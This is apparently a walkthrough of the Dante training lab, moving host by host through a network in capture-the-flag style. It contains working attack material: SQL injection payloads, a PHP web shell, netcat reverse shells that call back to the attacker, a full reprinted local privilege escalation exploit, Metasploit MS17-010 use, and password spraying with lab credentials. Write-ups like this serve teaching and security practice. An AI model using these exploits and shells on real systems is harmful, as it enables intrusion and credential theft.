DANTE{L0v3_m3_S0m3_H1J4CK1NG_XD}
output-5.0# 
```

# An open goal 172.16.1.5

now checking `172.16.1.5`
since from the previous nmap output we know

```zsh
PORT     STATE SERVICE
21/tcp   open  ftp
111/tcp  open  rpcbind
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
1433/tcp open  ms-sql-s
2049/tcp open  nfs
5985/tcp open  wsman
```

I checked ftp

```zsh
❯ proxychains -q lftp 172.16.1.5
lftp 172.16.1.5:~> ls
-r--r--r-- 1 ftp ftp             44 Jan 08  2021 flag.txt
lftp 172.16.1.5:/> get flag.txt
44 bytes transferred in 2 seconds (24 B/s)  
❯ cat flag.txt
DANTE{Ther3s_M0r3_to_pwn_so_k33p_searching!}
```

nothing more here after several attempts...

# Again and again - 172.16.1.12

```zsh
❯ sudo proxychains -q nmap -sT -Pn -T4 172.16.1.12
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-17 04:46 +0530
Nmap scan report for 172.16.1.12
Host is up (0.00s latency).
Not shown: 995 closed tcp ports (conn-refused)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
443/tcp  open  https
3306/tcp open  mysql

Nmap done: 1 IP address (1 host up) scanned in 210.49 seconds
```

so we have web ports open
root page leads us to xampp dashboard so I started enumerating directories with ffuf
```zsh
❯ ffuf -u http://172.16.1.12/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories.txt -x socks5://127.0.0.1:1080
________________________________________________

 :: Method           : GET
 :: URL              : http://172.16.1.12/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Proxy            : socks5://127.0.0.1:1080
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

img                     [Status: 301, Size: 231, Words: 14, Lines: 8, Duration: 829ms]
blog                    [Status: 301, Size: 232, Words: 14, Lines: 8, Duration: 522ms]
webalizer               [Status: 301, Size: 237, Words: 14, Lines: 8, Duration: 1619ms]
phpmyadmin              [Status: 403, Size: 1188, Words: 129, Lines: 46, Duration: 716ms]
dashboard               [Status: 301, Size: 237, Words: 14, Lines: 8, Duration: 603ms]
[WARN] Caught keyboard interrupt (Ctrl-C)
```

once I got the blog dir I started looking in it, 
![[blogsite.png]]

seeing a search button I instantly tried to pop an xss with basic payloads like `<script>alert('yay')</script>`
which actually worked, now keeping that in mind I started looking for other functionalities
visiting blogs I see this url `http://172.16.1.12/blog/category.php?id=4`
now I could try sqlmap on it, which  gave me the following result
```zsh
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=4' AND 9652=9652 AND 'yZXW'='yZXW

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: id=4' AND EXTRACTVALUE(5103,CONCAT(0x5c,0x7178716a71,(SELECT (ELT(5103=5103,1))),0x7162787171)) AND 'dLuZ'='dLuZ

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: id=4' AND (SELECT 3449 FROM (SELECT(SLEEP(5)))ySHI) AND 'itWV'='itWV

    Type: UNION query
    Title: Generic UNION query (NULL) - 2 columns
    Payload: id=-7712' UNION ALL SELECT NULL,CONCAT(0x7178716a71,0x73635369724876674768487375476475766f53666f4e51445956755063634372707a6c4174757857,0x7162787171)-- -
---
```
now dumping everything with `--dump`
we get a lot of tables
but among those there is one very specific table which caught my eyes as it contained some creds
Database: blog_admin_db
Table: membership_users
`[4 entries]`

there are 3 creds
- `admin::21232f297a57a5a743894a0e4a801fc3`
	`21232f297a57a5a743894a0e4a801fc3` cracked to `admin`
- `ben:ben@dante.htb:442179ad1de9c25593cabf625c0badb7`
	cracked md5 - `Welcometomyblog`
- `egre55:egre55@htb.com:d6501933a2e0ea1f497b87473051417f`
	cracked md5 - `egre55`

checking all the databases we find flag database

```zsh
available databases [7]:

[*] blog_admin_db
[*] flag
[*] information_schema
[*] mysql
[*] performance_schema
[*] phpmyadmin
[*] test
```

dumping gives us the flag

```zsh
Database: flag
Table: flag
[1 entry]
+------------------------------+
| flag                         |
+------------------------------+
| DANTE{wHy_y0U_n0_s3cURe?!?!} |
+------------------------------+
```

# Five doctors - 172.16.1.12
ssh gives the flag right away
with the creds `ben:Welcometomyblog`

```zsh
❯ proxychains -q ssh ben@172.16.1.12
...
...
ben@DANTE-NIX04:~$ ls 
Desktop  Documents  Downloads  examples.desktop  flag.txt  Music  Pictures  Public  Templates  Videos
ben@DANTE-NIX04:~$ cat flag.txt
DANTE{Pretty_Horrific_PH4IL!}
```

# Minus + minus = plus? - 172.16.1.12

checking around we see a `/home/julian` folder, though is empty
now checking same path and listing all files in the folders we find Downloads folder with `sudo-1.8.27` which is vulnerable to LPE
```zsh
ben@DANTE-NIX04:~$ sudo -u#-1 /bin/bash
root@DANTE-NIX04:/home/ben# whoami
root
```
now we can easily get our root flag

```zsh
root@DANTE-NIX04:/home/ben# cd /root
root@DANTE-NIX04:/root# ls
flag.txt
root@DANTE-NIX04:/root# cat flag.txt
DANTE{sudo_M4k3_me_@_Sandwich}
```

# Feeling fintastic - 172.16.1.17

port enumeration with nmap

```zsh
❯ sudo proxychains -q nmap -sT -Pn -T4 172.16.1.17
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-17 05:00 +0530
Nmap scan report for 172.16.1.17
Host is up (0.00s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT      STATE SERVICE
80/tcp    open  http
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
10000/tcp open  snet-sensor-mgmt

Nmap done: 1 IP address (1 host up) scanned in 310.51 seconds
```

we have a pcap file named monitor in smb

```zsh
❯ proxychains -q smbclient -N //172.16.1.17/forensics
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Fri Jun 26 02:31:36 2020
  ..                                  D        0  Wed Jun 10 16:59:28 2020
  monitor                             N   153489  Fri Jun 26 02:31:07 2020

		13865000 blocks of size 1024. 5859368 blocks available
```

port `10000` has web admin running and pcap while after opening in wireshark reveals the admin credentials
```
POST /session_login.cgi HTTP/1.1

Host: 172.16.88.154:10000
User-Agent: Mozilla/5.0 (Windows NT 10.0; rv:68.0) Gecko/20100101 Firefox/68.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://172.16.88.154:10000/session_login.cgi
Content-Type: application/x-www-form-urlencoded
Content-Length: 28
Origin: http://172.16.88.154:10000
DNT: 1
Connection: keep-alive
Cookie: redirect=1; testing=1; sid=x
Upgrade-Insecure-Requests: 1

user=admin&pass=Password6543
HTTP/1.0 302 Moved Temporarily
Date: Thu, 25 Jun 2020 21:01:01 GMT
Server: MiniServ/1.900
Set-Cookie: sid=2d35cb72e843b8ef6d0272407b427f20; path=/; httpOnly
Location: http://172.16.88.154:10000/
Connection: close
```

`admin:Password6543`

logging in and clicking on the terminal icon at the left menu gives us a root terminal which we can use to read the flag

```bash
[admin@localhost root]# whoami
root
[admin@localhost root]# id
uid=0(root) gid=0(root) groups=0(root)
[admin@localhost root]# ls
flag.txt
monitor.pcap
[admin@localhost root]# cat flag.txt
DANTE{SH4RKS_4R3_3V3RYWHERE}
```

Well we were instead supposed to exploit the RCE which we are being notified about in the notifications
`Webmin versions below 1.930 contain a remotely exploitable security hole and should be upgraded immediately! See http://www.webmin.com/security.html for more details.`
using `https://github.com/ADonisRian/Webmin-1.900-exploit-rce-/blob/main/webmin-1.900.py`
then get a root reverse shell and the flag
# Let's take this discussion elsewhere - 172.16.1.13

```zsh
Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2026-04-17 08:01 PDT

Nmap scan report for 172.16.1.13
Host is up (0.0011s latency).
Not shown: 65532 filtered ports
PORT    STATE SERVICE
80/tcp  open  http
443/tcp open  https
445/tcp open  microsoft-ds

Nmap done: 1 IP address (1 host up) scanned in 100.79 seconds
```

same web ports open but this time it seems its a windows machine now on port 80 it gives usual xampp dashboard so I had to use ffuf to find directories

```zsh
❯ ffuf -u 'http://172.16.1.13/FUZZ' -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories.txt -x socks5://127.0.0.1:1080
________________________________________________

 :: Method           : GET
 :: URL              : http://172.16.1.13/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Proxy            : socks5://127.0.0.1:1080
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

img                     [Status: 301, Size: 332, Words: 22, Lines: 10, Duration: 294ms]
webalizer               [Status: 403, Size: 1043, Words: 102, Lines: 43, Duration: 301ms]
phpmyadmin              [Status: 403, Size: 1202, Words: 127, Lines: 46, Duration: 278ms]
dashboard               [Status: 301, Size: 338, Words: 22, Lines: 10, Duration: 254ms]
discuss                 [Status: 301, Size: 336, Words: 22, Lines: 10, Duration: 296ms]
IMG                     [Status: 301, Size: 332, Words: 22, Lines: 10, Duration: 633ms]
[WARN] Caught keyboard interrupt (Ctrl-C)
```

`discuss` is what we are looking for
so we have a `Dante Technical Discussion Forum` on web port
in network tab we can see the user images are uploaded to `/discuss/ups/`
now using PHP cmd from `revshells.com` created a web shell and then using that uploading nc.exe to the windows machine we can get a reverse shell
`nc.exe -e cmd.exe tun0 9001`

```zsh
❯ proxychains -q nc -lnvp 9001
Listening on 0.0.0.0 9001
Connection received on 10.10.110.3 52587
Microsoft Windows [Version 10.0.18363.900]
(c) 2019 Microsoft Corporation. All rights reserved.

C:\xampp\htdocs\discuss\ups>whoami       
whoami
dante-ws01\gerald
```

and now the flag

```zsh
C:\Users\gerald\Desktop>type flag.txt
type flag.txt
DANTE{l355_t4lk_m04r_l15tening}
```

# Compare my numbers - 172.16.1.13
after checking the folders and files in the machine we find Druva folder inside Program Files (x86)

```zsh
PS C:\Program Files (x86)> ls
ls

    Directory: C:\Program Files (x86)
    
    
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----       18/03/2019     22:02                Common Files
d-----       13/07/2020     04:35                Druva
d-----       13/07/2020     06:39                Internet Explorer
d-----       18/03/2019     21:52                Microsoft.NET
d-----       18/03/2019     23:20                Windows Defender
d-----       18/03/2019     21:52                Windows Mail
d-----       13/07/2020     06:39                Windows Media Player
d-----       18/03/2019     23:23                Windows Multimedia Platform
d-----       18/03/2019     22:02                Windows NT
d-----       13/07/2020     06:39                Windows Photo Viewer
d-----       18/03/2019     23:23                Windows Portable Devices
d-----       18/03/2019     21:52                WindowsPowerShell
```


after that we check the version of inSync, if older versions have LPE exploits

```zsh
PS C:\Program Files (x86)\druva\insync> Get-ChildItem -Path "C:\Program Files (x86)\Druva\inSync" -Filter "inSync.exe" -Recurse | Select-Object -ExpandProperty VersionInfo

ProductVersion   FileVersion      FileName
--------------   -----------      --------
                                  C:\Program Files (x86)\Druva\inSync\inSync.exe
6.6.3            6.6.3            C:\Program Files (x86)\Druva\inSync\electron\inSyncClient\inSync.exe  
```

version 6.6.3
on exploit-db we can find the following exploit

```python
# Exploit Title: Druva inSync Windows Client 6.6.3 - Local Privilege Escalation
# Date: 2020-05-21
# Exploit Author: Matteo Malvica
# Credits: Chris Lyne for previous version's exploit 
# Vendor Homepage: druva.com
# Software Link: https://downloads.druva.com/downloads/inSync/Windows/6.6.3/inSync6.6.3r102156.msi
# Version: 6.6.3
# Tested on: Windows 10 1909-18363.778
# CVE: CVE-2020-5752
# Command injection in inSyncCPHwnet64 RPC service
# Runs as nt authority\system. so we have a local privilege escalation
# The path validation has been only implemented through a 'strncmp' function which can be bypassed by
# appending a directory traversal escape sequence at the end of the valid path.
# Writeup: https://www.matteomalvica.com/blog/2020/05/21/lpe-path-traversal/ 

# Example usage:
#python insync.py "windows\system32\cmd.exe /C net user Leon /add"
#python insync.py "windows\system32\cmd.exe /C net localgroup Administrators Leon /add"

import socket
import struct
import sys

if len(sys.argv) < 2:
    print "Usage: " + __file__ + " <quoted command to execute>"
    print "E.g. " + __file__ + " \"net user /add tenable\""
    sys.exit(0)

ip = '127.0.0.1'
port = 6064
command_line = 'C:\\ProgramData\\Druva\\inSync4\\..\\..\\..\\..\\..\\..\\..\\..\\' + sys.argv[1] 

def make_wide(str):
    new_str = ''
    for c in str:
        new_str += c
        new_str += '\x00'
    return new_str

hello = "inSync PHC RPCW[v0002]"

func_num = "\x05\x00\x00\x00"                                   # 05 is to run a command, passed as an agrument to CreateProcessW
command_line = make_wide(command_line)                          # converts ascii to UTF-8
command_length = struct.pack('<i', len(command_line))           # packed as little-endian integer
requests = [ hello, func_num, command_length, command_line ]    # sends each request separately

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect((ip, port))

i = 1
for req in requests:
    print 'Sending request' + str(i)
    sock.send(req)
    i += 1

sock.close()

print "Done."
```

and in C:\ we can also find a folder `Python27` to run the exploit
now after transferring `nc.exe` to machine and setting up a listener on our machine we can run the following command to get priv shell

```zsh
PS C:\users\gerald> C:\Python27\python.exe lpe.py "windows\system32\cmd.exe /c C:\users\gerald\nc.exe -e cmd.exe tun0-ip 9002"
Sending request1
Sending request2
Sending request3
Sending request4
Done.
```


```zsh
❯ nc -lnvp 9002
Listening on 0.0.0.0 9002
Connection received on 10.10.110.3 62834
Microsoft Windows [Version 10.0.18363.900]
(c) 2019 Microsoft Corporation. All rights reserved.

C:\WINDOWS\system32>
```

now we can read the flag

```zsh
c:\Users\Administrator\Desktop>type flag.txt
type flag.txt
DANTE{Bad_pr4ct1ces_Thru_strncmp}
```


# Congratulations to a perfect pear - 172.16.1.102

```zsh
❯ sudo proxychains -q nmap -sT -Pn -T4 172.16.1.102
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-17 07:03 +0530
Nmap scan report for 172.16.1.102
Host is up (0.00s latency).
Not shown: 992 closed tcp ports (conn-refused)
PORT     STATE SERVICE
80/tcp   open  http
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
443/tcp  open  https
445/tcp  open  microsoft-ds
3306/tcp open  mysql
3389/tcp open  ms-wbt-server
5985/tcp open  wsman

Nmap done: 1 IP address (1 host up) scanned in 396.21 seconds
```

port 80 has `Online Marriage Registration System @ 2020` which has user and admin registration,
![[onlinemarriagereg.png]]
rergistration form has an image upload functionality, trying basic php payload in image upload

```php
<?php echo shell_exec($_REQUEST['cmd']); ?>
```
{: file="shell.php"}

we also have a exploit available on exploit-db `https://www.exploit-db.com/exploits/49557`
for RCE, now for reverse shell I uploaded nc.exe on the server and ran that whilst my listener

```zsh
❯ proxychains -q python rce.py -u http://172.16.1.102/ -c "powershell wget tun0-ip:8000/nc64_2.exe -o nc.exe" -m 3453453453 -p 123
[+] PHP shell uploaded
[+] Command output
```

get a reverse shell

```zsh
❯ proxychains -q python rce.py -u http://172.16.1.102/ -c ".\nc.exe -e cmd.exe tun0-ip 9001" -m 3453453453 -p 123
[+] PHP shell uploaded
```

we get a connection back!
```zsh
❯ nc -lnvp 9001
Listening on 0.0.0.0 9001
Connection received on 10.10.110.3 41741
Microsoft Windows [Version 10.0.19042.1766]
(c) Microsoft Corporation. All rights reserved.

C:\Apache24\htdocs\user\images>
```

```powershell
PS C:\Users\blake\desktop> type flag.txt
type flag.txt
DANTE{U_M4y_Kiss_Th3_Br1d3}
```

# MinatoTW strikes again - 172.16.1.102
---

now after checking some files I found a very interesting file sitting in C:\Apps

```Powershell
PS C:\Apps> ls  


    Directory: C:\Apps


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         7/18/2022  10:32 PM         415232 SERVER.EXE
```

then I transferred the file to my machine and opened it on IDA
strings shows some interesting stuff happening with socket

![[serverstrings.png]]

we can probably guess the credentials from strings as `Admin:P@$$worD`
which is being used in this logic check here

![[credlogicserver.png]]

checking function calls of `sub_10476D10`
called here
```C
int sub_1047199C()
{
  return sub_10476D10();
}
```

checking for `sub_1047199C`
we have `sub_10476D80` as our another imp function
so main actually calls `sub_1047340E();` which is a wrapper for `sub_10476D80`

---
for priv esc I used `GodPotato-NET4.exe`

```cmd
c:\Users\blake>.\GodPotato-NET4.exe -cmd "C:\Apache24\htdocs\user\images\nc.exe -t -e C:\Windows\System32\cmd.exe tun0 9004"
[*] CombaseModule: 0x140729281413120
[*] DispatchTable: 0x140729283864008
[*] UseProtseqFunction: 0x140729283196640
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\acf4021e-0ace-41e1-9684-c317d4b6397f\pipe\epmapper
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00001802-1718-ffff-7c5a-10c30b5d2b81
[*] DCOM obj OXID: 0xdbc3a4cd429704b6
[*] DCOM obj OID: 0x94f79a354a210ee1
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 904 Token:0x784  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 4268
```

with my listener on 9004

```cmd
c:\Users\Administrator\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is EF32-6694

 Directory of c:\Users\Administrator\Desktop

07/18/2022  10:23 PM    <DIR>          .
07/18/2022  10:23 PM    <DIR>          ..
07/18/2022  10:23 PM                30 flag.txt
               1 File(s)             30 bytes
               2 Dir(s)   9,028,177,920 bytes free

c:\Users\Administrator\Desktop>type flag.txt
type flag.txt
DANTE{D0nt_M3ss_With_MinatoTW}
```

# That just blew my mind - 172.16.1.20

```
❯ sudo proxychains -q nmap -sT -Pn -T4 172.16.1.20
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-17 06:13 +0530

Nmap scan report for 172.16.1.20
Host is up (0.00s latency).
Not shown: 977 closed tcp ports (conn-refused)
PORT      STATE SERVICE
22/tcp    open  ssh
53/tcp    open  domain
80/tcp    open  http
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
443/tcp   open  https
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
49157/tcp open  unknown
49158/tcp open  unknown
49159/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 300.33 seconds
```

![[winserver2012r2.png]]

opening the web page first gives us an idea its running an old windows server 2012 r2 which is vulnerable to RCE
we can exploit it using metasploit

```zsh
msf > use exploit/windows/smb/ms17_010_psexec
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
msf exploit(windows/smb/ms17_010_psexec) > set RHOSTS 172.16.1.20
RHOSTS => 172.16.1.20
msf exploit(windows/smb/ms17_010_psexec) > set Proxies socks5:127.0.0.1:1080
Proxies => socks5:127.0.0.1:1080
msf exploit(windows/smb/ms17_010_psexec) > check
[*] 172.16.1.20:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 172.16.1.20:445       - Host is likely VULNERABLE to MS17-010! - Windows Server 2012 R2 Standard 9600 x64 (64-bit)
[*] 172.16.1.20:445       - Scanned 1 of 1 hosts (100% complete)
[+] 172.16.1.20:445 - The target is vulnerable.
msf exploit(windows/smb/ms17_010_psexec) > 
```

we can see the target host is vulnerable

```zsh
msf exploit(windows/smb/ms17_010_psexec) > set payload windows/shell_bind_tcp
payload => windows/shell_bind_tcp
msf exploit(windows/smb/ms17_010_psexec) > run
[*] 172.16.1.20:445 - Target OS: Windows Server 2012 R2 Standard 9600
[*] 172.16.1.20:445 - Built a write-what-where primitive...
[+] 172.16.1.20:445 - Overwrite complete... SYSTEM session obtained!
[*] 172.16.1.20:445 - Selecting PowerShell target
[*] 172.16.1.20:445 - Executing the payload...
[+] 172.16.1.20:445 - Service start timed out, OK if running a command or non-service executable...
[*] Started bind TCP handler against 172.16.1.20:4444
[*] Command shell session 1 opened (127.0.0.1:36135 -> 127.0.0.1:1080) at 2026-05-24 15:36:23 +0530


Shell Banner:
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Windows\system32>
-----
          

C:\Windows\system32>
```

now the flag

```cmd
C:\Users\katwamba\Desktop>type flag.txt
type flag.txt
DANTE{Feel1ng_Blu3_or_Zer0_f33lings?}
```

# mrb3n leaves his mark - 172.16.1.20

interesting file in katwamba's user dir

```cmd

 Volume in drive C has no label.
 Volume Serial Number is 0576-7346

 Directory of C:\Users\katwamba

05/24/2026  09:32 AM    <DIR>          .
05/24/2026  09:32 AM    <DIR>          ..
08/05/2020  03:06 PM    <DIR>          .ssh
05/24/2026  03:08 AM            95,368 certenroll.log
07/10/2020  07:46 PM    <DIR>          Contacts
04/14/2021  10:44 AM    <DIR>          Desktop
09/29/2020  07:45 PM    <DIR>          Documents
05/24/2026  10:58 AM    <DIR>          Downloads
07/10/2020  07:46 PM    <DIR>          Favorites
07/10/2020  07:46 PM    <DIR>          Links
07/10/2020  07:46 PM    <DIR>          Music
07/10/2020  07:46 PM    <DIR>          Pictures
07/10/2020  07:46 PM    <DIR>          Saved Games
07/10/2020  07:46 PM    <DIR>          Searches
07/10/2020  07:46 PM    <DIR>          Videos
```

```cmd
 Volume in drive C has no label.
 Volume Serial Number is 0576-7346

 Directory of C:\Users\katwamba\Desktop

04/14/2021  10:44 AM    <DIR>          .
04/14/2021  10:44 AM    <DIR>          ..
06/10/2020  01:32 PM             8,790 employee_backup.xlsx
01/08/2021  01:29 PM                37 flag.txt
               2 File(s)          8,827 bytes
               2 Dir(s)   5,716,795,392 bytes free
```

making a new session and downloading both log and xlsx file with meterpreter

```
meterpreter > download "C:\Users\katwamba\certenroll.log"
[*] Downloading: C:\Users\katwamba\certenroll.log ->

meterpreter > download "C:\Users\katwamba\Desktop\employee_backup.xlsx"
[*] Downloading: C:\Users\katwamba\Desktop\employee_backup.xlsx ->
```

xlsx file has some users and passwords (passwords were hidden in column B)

| user        | password                       |
| ----------- | ------------------------------ |
| asmith      | Princess1                      |
| smoggat     | Summer2019                     |
| tmodle      | P45678!                        |
| ccraven     | Password1                      |
| kploty      | Teacher65                      |
| jbercov     | 4567Holiday1                   |
| whaguey     | acb123                         |
| dcamtan     | WorldOfWarcraft67              |
| tspadly     | RopeBlackfieldForwardslash     |
| ematlis     | JuneJuly1TY                    |
| fglacdon    | FinalFantasy7                  |
| tmentrso    | 65RedBalloons                  |
| dharding    | WestminsterOrange5             |
| smillar     | MarksAndSparks91               |
| bjohnston   | Bullingdon1                    |
| iahmed      | Sheffield23                    |
| plongbottom | PowerfixSaturdayClub777        |
| jcarrot     | Tanenbaum0001                  |
| lgesley     | SuperStrongCantForget123456789 |
well that could be useful to us later

```cmd
C:\Users>hostname
hostname
DANTE-DC01

C:\Users>net user
net user

User accounts for \\

-------------------------------------------------------------------------------
Administrator            Guest                    katwamba                 
krbtgt                   mrb3n                    SelfHealUser             
xadmin                   
The command completed with one or more errors.


C:\Users>net user mrb3n
net user mrb3n
User name                    mrb3n
Full Name                    mrb3n
Comment                      mrb3n was here. I used keep my password S3kur1ty2020! here but have since stopped.  DANTE{1_jusT_c@nt_st0p_d0ing_th1s}
User's comment               
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            7/31/2020 4:43:25 PM
Password expires             1/27/2021 4:43:25 PM
Password changeable          7/31/2020 4:43:25 PM
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script                 
User profile                 
Home directory               
Last logon                   Never

Logon hours allowed          All

Local Group Memberships      
Global Group memberships     *Domain Users         
The command completed successfully.


C:\Users>
```

we have the flag as well as another user `mrb3n:S3kur1ty2020!`

# Update the policy! - 172.16.1.101

```zsh
❯ sudo proxychains -q nmap -sT -Pn -T4 172.16.1.101
[sudo] password for nicetrykiddo: 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-17 07:03 +0530
Stats: 0:01:06 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 17.80% done; ETC: 07:09 (0:05:05 remaining)
Stats: 0:06:07 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 92.30% done; ETC: 07:10 (0:00:31 remaining)
Nmap scan report for 172.16.1.101
Host is up (0.00s latency).
Not shown: 995 closed tcp ports (conn-refused)
PORT     STATE SERVICE
21/tcp   open  ftp
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
5985/tcp open  wsman

Nmap done: 1 IP address (1 host up) scanned in 398.78 seconds
```

now I tried the `mrb3n:S3kur1ty2020!` creds on ftp which was not accessible via guest but authentication failed then I tried the users we got from excel sheet
making user.txt and pass.txt and using them for password spraying

```zsh
❯ proxychains -q nxc ftp 172.16.1.101 -u user.txt -p pass.txt --no-bruteforce --continue-on-success
FTP         172.16.1.101    21     172.16.1.101     [-] asmith:Princess1 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] smoggat:Summer2019 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] tmodle:P45678! (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] ccraven:Password1 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] kploty:Teacher65 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] jbercov:4567Holiday1 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] whaguey:acb123 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] dcamtan:WorldOfWarcraft67 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] tspadly:RopeBlackfieldForwardslash (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] ematlis:JuneJuly1TY (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] fglacdon:FinalFantasy7 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] tmentrso:65RedBalloons (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [+] dharding:WestminsterOrange5
FTP         172.16.1.101    21     172.16.1.101     [-] smillar:MarksAndSparks91 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] bjohnston:Bullingdon1 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] iahmed:Sheffield23 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] plongbottom:PowerfixSaturdayClub777 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] jcarrot:Tanenbaum0001 (Response:530 Login or password incorrect!)
FTP         172.16.1.101    21     172.16.1.101     [-] lgesley:SuperStrongCantForget123456789 (Response:530 Login or password incorrect!)
```

there we have it `dharding:WestminsterOrange5`

```zsh
❯ proxychains -q lftp dharding@172.16.1.101
Password: 
lftp dharding@172.16.1.101:~> dir                
-r--r--r-- 1 ftp ftp            261 Jul 13  2020 Remote login.txt
lftp dharding@172.16.1.101:/> 
```

transferring and checking contents 

```zsh
❯ cat Remote\ login.txt
Dido,
I've had to change your account password due to some security issues we have recently become aware of

It's similar to your FTP password, but with a different number (ie. not 5!)

Come and see me in person to retrieve your password.

thanks,
James
```

now the password for smb and winrm is `WestminsterOrange5` but instead of 5 its a different digit
lets try

```zsh
❯ printf 'WestminsterOrange%s\n' {1..100} > dharding.txt
❯ proxychains -q nxc smb 172.16.1.101 -u 'dharding' -p dharding.txt --continue-on-success
SMB         172.16.1.101    445    DANTE-WS02       [*] Windows 10 / Server 2019 Build 18362 x64 (name:DANTE-WS02) (domain:DANTE-WS02) (signing:False) (SMBv1:None)
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange1 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange2 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange3 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange4 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange5 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange6 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange7 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange8 STATUS_LOGON_FAILURE 
